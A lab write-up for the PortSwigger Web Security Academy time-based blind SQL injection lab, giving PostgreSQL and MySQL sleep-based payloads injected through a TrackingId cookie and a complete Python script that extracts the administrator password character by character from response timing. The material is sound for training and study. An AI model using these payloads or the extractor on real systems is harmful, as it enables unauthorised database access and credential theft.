---
title: "Time-Based Blind SQL Injection Data Exfiltration | PortSwigger"
description: >-
  Time-Based Blind SQL Injection Data Exfiltration notes for PortSwigger Web Security Academy labs, including exploitation workflow, payload testing, Burp Suite validation, and remediation context.
icon: database
layout:
  width: default
  title:
    visible: true
  description:
    visible: false
  tableOfContents:
    visible: true
  outline:
    visible: true
  pagination:
    visible: false
  metadata:
    visible: true
  tags:
    visible: true
  actions:
    visible: true
---
# Time-Based Blind SQL Injection Data Exfiltration

### Blind SQL Injection with Time Delays and Information Retrieval

{% embed URL="https://portswigger.net/web-security/SQL-injection/blind/lab-time-delays-info-retrieval" %}

The value of the `TrackingId` cookie is interpolated in a  synchronous  SQL query. A conditional break (`SLEEP` / `pg_sleep`) is triggered when an assertion is true; The information is derived by measuring the response time (i.e. delay if true condition).

#### PostgreSQL

* Sleep 5 s simple :

```
TrackingId=<BASE>' || pg_sleep(5) || '
```

* Conditionnelle (tester si `username='administrator'` → 5 s) :

```
TrackingId=<BASE>' || (SELECT CASE WHEN (SELECT 'a' FROM users WHERE username='administrator')='a' THEN pg_sleep(5) ELSE pg_sleep(0) END) || '
```

* Test password length = 20:

```
TrackingId=<BASE>' || (SELECT CASE WHEN (SELECT LENGTH(password) FROM users WHERE username='administrator') = 20 THEN pg_sleep(5) ELSE pg_sleep(0) END) || '
```

* Test character at `pos` position:

```
TrackingId=<BASE>' || (SELECT CASE WHEN (SELECT SUBSTRING(password, {pos}, 1) FROM users WHERE username='administrator') = '{char}' THEN pg_sleep(5) ELSE pg_sleep(0) END) || '
```

> Postgres Note: sometimes the `FROM` position must be adjusted according to the injected request; the above examples are common patterns.

#### MySQL

* Sleep 5 s simple :

```
TrackingId=<BASE>' AND SLEEP(5)-- -
```

* Conditionnelle (substring) :

```
TrackingId=<BASE>' OR IF(SUBSTRING((SELECT password FROM users WHERE username='administrator'), {pos}, 1) = '{char}', SLEEP(5), 0)-- -
```

* Tester longueur = N :

```
TrackingId=<BASE>' OR IF(LENGTH((SELECT password FROM users WHERE username='administrator')) = {N}, SLEEP(5), 0)-- -
```

> MySQL: `IF(condition, sleep(sec), 0)` is the standard form; use `SUBSTRING(...)` and `LENGTH(...)`.

***

### Concrete Examples (full cookie)

Assume `BASE=abc123` and session `'SESSION=XYZ'`.

* Postgres — character test pos=1== 'a':

```
Cookie: TrackingId=abc123' || (SELECT CASE WHEN (SELECT SUBSTRING(password,1,1) FROM users WHERE username='administrator')='a' THEN pg_sleep(5) ELSE pg_sleep(0) END) || '; Session=XYZ
```

* MySQL — character test pos=1== 'a':

```
Cookie: TrackingId=abc123' OR IF(SUBSTRING((SELECT password FROM users WHERE username='administrator'),1,1)='a', SLEEP(5), 0)-- -; Session=XYZ
```

### Automated Python Script (corrected, Postgres & MySQL Adaptable)

This script measures latency and reconstructs character by character. Parameters: `TARGET`, `BASE_TRACKING`, `SESSION`, `DBMS` (`'postgres'` or `'mysql'`), alphabet, expected delay (`SLEEP_SEC`) and `MAX_LEN`.

```python
#!/usr/bin/env python3
"""
Time-based blind SQLi extractor (Postgres / MySQL)
Usage: configure TARGET, BASE_TRACKING, SESSION, DBMS, then run.
Run ONLY in an authorized environment.
"""

import requests, time, string, sys, signal

# ------------- CONFIG -------------
TARGET = "https://EXAMPLE.web-security-academy.net/"
BASE_TRACKING = "test"            # legitimate part of the TrackingId
SESSION_VALUE = "SESSION_VALUE"
DBMS = "postgres"                 # "postgres" or "mysql"
SLEEP_SEC = 5                     # server-side delay triggered
THRESHOLD = SLEEP_SEC - 1.0       # if response > threshold => condition is true
ALPHABET = string.ascii_lowercase + string.digits  # adjust as needed
MAX_LEN = 30
TIMEOUT = SLEEP_SEC + 5
# ------------- /CONFIG -------------

HEADERS = {"User-Agent": "Mozilla/5.0"}

def build_payload(sgdb, pos, ch):
    if sgdb == "postgres":
        # condition: substring(password,pos,1) = 'ch'
        cond = f"(SELECT CASE WHEN (SELECT SUBSTRING(password,{pos},1) FROM users WHERE username='administrator') = '{ch}' THEN pg_sleep({SLEEP_SEC}) ELSE pg_sleep(0) END)"
        payload = f"{BASE_TRACKING}' || {cond} || '"
    elif sgdb == "mysql":
        # IF(SUBSTRING((SELECT password ...),pos,1) = 'ch', SLEEP(X), 0)
        cond = f"IF(SUBSTRING((SELECT password FROM users WHERE username='administrator' LIMIT 1),{pos},1)='{ch}', SLEEP({SLEEP_SEC}), 0)"
        payload = f"{BASE_TRACKING}' OR {cond}-- -"
    else:
        raise ValueError("Unsupported DBMS")
    return payload

def send_request(payload):
    cookies = {"TrackingId": payload, "Session": SESSION_VALUE}
    t0 = time.time()
    try:
        r = requests.get(TARGET, cookies=cookies, headers=HEADERS, timeout=TIMEOUT, verify=True, allow_redirects=False)
    except requests.exceptions.RequestException as e:
        return None, None
    dt = time.time() - t0
    return r, dt

def extract_password():
    pwd = ""
    for pos in range(1, MAX_LEN + 1):
        found = False
        for ch in ALPHABET:
            payload = build_payload(DBMS, pos, ch)
            _, dt = send_request(payload)
            if dt is None:
                print("[!] request failed, retry or check the connection")
                sys.exit(1)
            # debug: print(f"pos={pos} try={ch} dt={dt:.2f}s")
            if dt > THRESHOLD:
                pwd += ch
                print(f"[+] pos={pos} -> '{ch}'  (dt={dt:.2f}s)")
                found = True
                break
        if not found:
            print(f"[-] No character found at position {pos} -> fin probable")
            break
    return pwd

def sigint_handler(sig, frame):
    print("/nInterrupted. Exiting.")
    sys.exit(0)

if __name__ == "__main__":
    signal.signal(signal.SIGINT, sigint_handler)
    print("[*] Starting extraction (time-based)")
    recovered = extract_password()
    print(f"/n[=] Recovered password (partial/estimated): {recovered}/n")
```

* For **Postgres**, `DBMS="postgres"`.
* For **MySQL**, `DBMS="mysql"`.
* Reduce `ALPHABET` If you know charset (huge gain).
* Adjusts `MAX_LEN` / `SLEEP_SEC` according to target.
* Retrieval/exponential management backoff if necessary.

<figure><img src="../../.gitbook/assets/{CB5762C5-7E48-4BA9-893E-80772DF51EFA}.png" alt=""><figcaption></figcaption></figure>
